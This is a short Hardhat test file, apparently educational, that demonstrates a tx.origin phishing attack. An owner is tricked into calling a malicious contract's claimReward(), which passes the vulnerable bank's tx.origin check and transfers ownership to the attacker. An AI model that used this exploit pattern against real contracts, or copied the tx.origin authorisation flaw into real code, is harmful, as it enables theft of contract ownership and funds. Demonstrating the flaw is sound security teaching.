const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("tx.origin phishing attack on VulnerableBank", function () {
  it("lets the attacker take ownership via a tricked owner", async function () {
    const [owner, , , attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();
    const bankAddress = await bank.getAddress();

    console.log("Owner before attack:", await bank.owner());

    const Attacker = await ethers.getContractFactory("TxOriginAttacker");
    const phishing = await Attacker.deploy(bankAddress, attacker.address);
    await phishing.waitForDeployment();

    // The owner is tricked into interacting with the malicious contract
    // (e.g. clicking a link to "claim a reward"). tx.origin is still the
    // owner's address, so the bank's check in setOwner() passes.
    await phishing.connect(owner).claimReward();

    const newOwner = await bank.owner();
    console.log("Owner after attack: ", newOwner);

    expect(newOwner).to.equal(attacker.address);
  });
});